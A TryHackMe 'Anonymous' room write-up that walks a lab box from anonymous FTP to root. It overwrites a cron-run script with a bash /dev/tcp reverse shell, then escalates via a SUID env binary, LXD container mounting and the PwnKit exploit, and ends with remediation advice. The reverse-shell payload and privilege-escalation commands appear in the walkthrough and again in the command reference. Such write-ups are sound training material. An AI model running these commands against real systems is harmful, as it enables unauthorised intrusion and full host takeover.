# TryHackMe — "Anonymous" Room Writeup

> **Note:** This writeup is for educational purposes, based on the walkthrough we worked through together. Target IP `10.114.190.11`, attacker Kali `192.168.198.30` (adjust to your own THM tun0 IP).

---

## 1. Overview

**Room:** Anonymous  
**Difficulty:** Easy/Medium  
**OS:** Linux (Ubuntu 18.04, kernel 4.15)  
**Goal:** Enumerate services, gain initial access, escalate to root, capture `user.txt` and `root.txt`.

**Attack chain summary:**
1. Anonymous FTP login → writable `clean.sh` in `/var/ftp/scripts/`
2. Cron runs `clean.sh` every minute → overwrite with reverse shell → shell as `namelessone`
3. `namelessone` is in the `lxd` group (and `/usr/bin/env` is SUID) → privesc to root
4. Read flags

---

## 2. Enumeration

### 2.1 Port scan

```bash
nmap -sV -sC -A -O -oN Anon.txt 10.114.190.11
```

**Open ports:**

| Port | Service | Version |
|------|---------|---------|
| 21 | FTP | vsftpd 2.0.8+ (anonymous login allowed) |
| 22 | SSH | OpenSSH 7.6p1 Ubuntu |
| 139/445 | SMB | Samba smbd 3.X–4.X (WORKGROUP) |
| (host script) | | Linux 4.15, Ubuntu 18.04 |

The NSE script `ftp-anon` confirms **anonymous FTP login is allowed** and reveals a directory `scripts` with `writeable` permissions.

### 2.2 FTP enumeration

```bash
ftp 10.114.190.11
# Name: anonymous
# Password: (blank)
```

```ftp
ftp> cd scripts
ftp> ls
-rwxr-xrwx    1 1000  1000   314 Jun 04  2020 clean.sh
-rw-rw-r--    1 1000  1000  1032 Dec 25 17:16 removed_files.log
-rw-r--r--    1 1000  1000    68 May 12  2020 to_do.txt

ftp> more to_do.txt
I really need to disable the anonymous login...it's really not safe

ftp> more clean.sh
#!/bin/bash
tmp_files=0
echo $tmp_files
if [ $tmp_files=0 ]
then
    echo "Running cleanup script:  nothing to delete" >> /var/ftp/scripts/removed_files.log
else
    for LINE in $tmp_files; do
        rm -rf /tmp/$LINE && echo "$(date) | Removed file /tmp/$LINE" >> /var/ftp/scripts/removed_files.log
    done
fi
```

**Key observations:**
- `clean.sh` has permissions `-rwxr-xrwx` — **world-writable**.
- `removed_files.log` shows "Running cleanup script: nothing to delete" repeated many times → **cron is executing `clean.sh` periodically** (every minute, based on timestamps).
- Therefore: overwrite `clean.sh` → get code execution on schedule.

---

## 3. Initial Access — Cron Injection

### 3.1 Prepare reverse shell payload

Determine your reachable IP on the THM network (usually `tun0`):

```bash
ip a | grep tun0
```

Create `clean.sh` locally on Kali:

```bash
cat << 'EOF' > clean.sh
#!/bin/bash
bash -i >& /dev/tcp/<YOUR_TUN0_IP>/4444 0>&1
EOF
```

> ⚠️ Use Unix line endings. Ensure the IP is the one the target can route back to (THM `tun0`, **not** your `192.168.198.30` eth0 address unless routing allows it).

### 3.2 Start listener

```bash
nc -lvnp 4444
```

### 3.3 Upload over FTP

```bash
ftp 10.114.190.11
# anonymous / blank
cd scripts
put clean.sh
bye
```

Wait up to 1–2 minutes for cron to run the script.

### 3.4 Catch the shell

```bash
nc -lvnp 4444
```

You should receive a shell. Verify:

```bash
id
# uid=1000(namelessone) gid=1000(namelessone) groups=1000(namelessone),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),108(lxd)
```

**User flag** is typically at `/home/namelessone/user.txt`:

```bash
cat ~/user.txt
```

(If the shell is unstable, upgrade it: `python3 -c 'import pty; pty.spawn("/bin/bash")'`, then `export TERM=xterm`.)

---

## 4. Privilege Escalation

### 4.1 Enumeration

```bash
id
groups
sudo -l          # requires password we don't have
uname -a         # Linux ... 4.15 ...
lxc --version    # 3.0.3
ls -la /var/lib/lxd/unix.socket
# srw-rw---- 1 root lxd 0 ... /var/lib/lxd/unix.socket
find / -perm -u=s -type f 2>/dev/null
```

**Findings:**
- `namelessone` is in the **`lxd` group** (gid 108).
- The LXD Unix socket exists and is `root:lxd` group-writable.
- `/usr/bin/env` is **SUID root**.
- `/usr/bin/pkexec` is present and SUID (Ubuntu 18.04 → PwnKit candidate).
- SMB ports are open (secondary vector).

### 4.2 Route A — `/usr/bin/env` SUID (fastest)

`/usr/bin/env` is SUID. Per GTFOBins:

```bash
/usr/bin/env /bin/sh -p
```

`-p` preserves the effective UID. Check:

```bash
id
# euid=0(root) expected
```

If `euid=0`, you're effectively root:

```bash
cat /root/root.txt
```

### 4.3 Route B — LXD group privesc

LXD daemon runs as root; being in the `lxd` group lets you create a **privileged** container and mount the host root filesystem.

**On Kali**, fetch an Alpine LXD image:

```bash
wget https://images.lxd.canonical.com/images/alpine/3.18/amd64/default/<DATE>/lxd.tar.xz
wget https://images.lxd.canonical.com/images/alpine/3.18/amd64/default/<DATE>/rootfs.squashfs
```

Or use the official `alpine` image from `https://images.linuxcontainers.org`. Transfer both files to the target, e.g.:

```bash
# On Kali
python3 -m http.server 8000
# On target shell
wget http://<KALI_IP>:8000/lxd.tar.xz
wget http://<KALI_IP>:8000/rootfs.squashfs
```

**On target:**

```bash
lxc image import lxd.tar.xz rootfs.squashfs --alias alpine
lxc image list
lxc init alpine privesc -c security.privileged=true
lxc config device add privesc host-root disk source=/ path=/mnt/root recursive=true
lxc start privesc
lxc exec privesc /bin/sh
```

Inside the container (as root):

```bash
cd /mnt/root
cat /mnt/root/root/root.txt
```

If `lxc` complains about no storage pool:

```bash
lxd init --auto
```

### 4.4 Route C — PwnKit (CVE-2021-4034)

`/usr/bin/pkexec` is SUID and polkit on Ubuntu 18.04 is vulnerable. On Kali:

```bash
git clone https://github.com/berdav/CVE-2021-4034.git
cd CVE-2021-4034 && make
```

Transfer the compiled `cve-2021-4034` binary and `Makefile`/`gconv` payload to the target (e.g., `python3 -m http.server` + `wget`), then run:

```bash
./cve-2021-4034
id
```

Expected: `uid=0(root)`.

---

## 5. Root Flag

Whichever route worked:

```bash
cat /root/root.txt
```

Typical THM flag format: `THM{...}`.

---

## 6. Root Cause & Remediation

**What went wrong:**
1. **Anonymous FTP enabled** — unnecessary exposure; allows unauthenticated file access.
2. **World-writable script (`clean.sh`) executed by cron** — direct code execution channel.
3. **Cron running user-controlled script** — should be root-owned, mode `0750`, not writable by group/others.
4. **LXD group membership for a regular user** — effectively root-equivalent; should not be granted casually.
5. **SUID `/usr/bin/env`** — non-standard; misconfigured binary that trivially yields root.
6. **Unpatched polkit (`pkexec`)** — PwnKit vulnerability unpatched on Ubuntu 18.04.

**Fixes:**
- Disable anonymous FTP (`anonymous_enable=NO` in `vsftpd.conf`).
- Remove world-write on scripts; enforce ownership `root:root` and mode `0750`.
- Do not grant `lxd` group membership to non-admin users.
- `chmod u-s /usr/bin/env` (and audit SUID binaries).
- Patch polkit / upgrade the OS.
- Restrict SSH and SMB to trusted networks; enumerate and clean up SMB shares.

---

## 7. Key Lessons

- **Enumeration first:** Nmap's `ftp-anon` NSE script and the `-rwxr-xrwx` permission were the whole entry point.
- **Cron + writable script** is a classic, reliable initial-access pattern — check `removed_files.log` timestamps to confirm the interval.
- **Group membership matters:** `lxd`, `docker`, `sudo`, `adm` are root-equivalent. `id` output is the first privesc checkpoint.
- **Always check for non-standard SUID binaries** — `/usr/bin/env` was the quickest path.
- **Network routing:** In THM rooms, use the `tun0` IP for reverse shells, not your NAT/eth0 address. Verify with `ip a`.

---

## 8. Quick Command Reference

```bash
# Enumeration
nmap -sV -sC -A -O -oN Anon.txt <TARGET>
ftp <TARGET>                     # anonymous

# Payload
cat << 'EOF' > clean.sh
#!/bin/bash
bash -i >& /dev/tcp/<TUN0_IP>/4444 0>&1
EOF
nc -lvnp 4444
# upload via ftp put clean.sh

# Shell upgrade
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm

# Privesc checks
id; groups
sudo -l
find / -perm -u=s -type f 2>/dev/null
lxc --version; ls -la /var/lib/lxd/unix.socket

# Quick root (env SUID)
/usr/bin/env /bin/sh -p
id

# Flags
cat /home/namelessone/user.txt
cat /root/root.txt
```
